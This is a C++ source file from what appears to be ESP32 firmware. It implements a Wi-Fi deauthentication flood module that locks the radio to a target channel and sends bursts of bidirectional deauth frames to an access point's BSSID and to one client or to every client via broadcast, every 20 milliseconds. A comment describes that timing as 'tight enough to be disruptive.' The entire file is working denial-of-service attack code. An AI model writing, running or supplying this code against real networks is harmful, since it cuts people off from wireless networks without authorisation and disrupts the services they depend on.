#include "DeauthFlood.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include <string.h>
#include "../../Log.h"
#include "../../NetManager.h"
#include "RawTx.h"

// Gap between bursts -- tight enough to be disruptive, loose enough that
// the UI task and button poller still get CPU.
namespace {
constexpr uint32_t BURST_GAP_MS = 20;
}  // namespace

bool DeauthFlood::destIsBroadcast() const {
  for (int i = 0; i < 6; i++) {
    if (dest_[i] != 0xFF) return false;
  }
  return true;
}

void DeauthFlood::begin(const uint8_t *bssid, const char *ssid, uint8_t channel,
                        const uint8_t *destMac) {
  memcpy(bssid_, bssid, 6);
  if (destMac) {
    memcpy(dest_, destMac, 6);
  } else {
    memset(dest_, 0xFF, 6);
  }
  strlcpy(ssid_, ssid && ssid[0] ? ssid : "hidden", sizeof(ssid_));
  channel_ = channel < 1 ? 1 : (channel > 14 ? 14 : channel);
  framesSent_ = 0;
  lastTxMs_ = 0;
  active_ = true;
  Net::parkRadio();
  esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);
  if (destIsBroadcast()) {
    Log::info("DeauthFlood: start '%s' CH%02d dest=broadcast bi", ssid_,
              channel_);
  } else {
    Log::info("DeauthFlood: start '%s' CH%02d dest=%02X:%02X:%02X:%02X:%02X:%02X bi",
              ssid_, channel_, dest_[0], dest_[1], dest_[2], dest_[3], dest_[4],
              dest_[5]);
  }
}

void DeauthFlood::end() {
  if (!active_) return;
  active_ = false;
  Net::unparkRadio();
  Log::info("DeauthFlood: stop after %lu frames", (unsigned long)framesSent_);
}

void DeauthFlood::sendBurst() {
  framesSent_ += RawTx::txBidirectionalBurst(bssid_, dest_);
}

void DeauthFlood::tick() {
  if (!active_) return;
  if (millis() - lastTxMs_ < BURST_GAP_MS) return;
  lastTxMs_ = millis();
  // Re-assert channel each burst in case something else nudged the radio.
  esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);
  sendBurst();
}
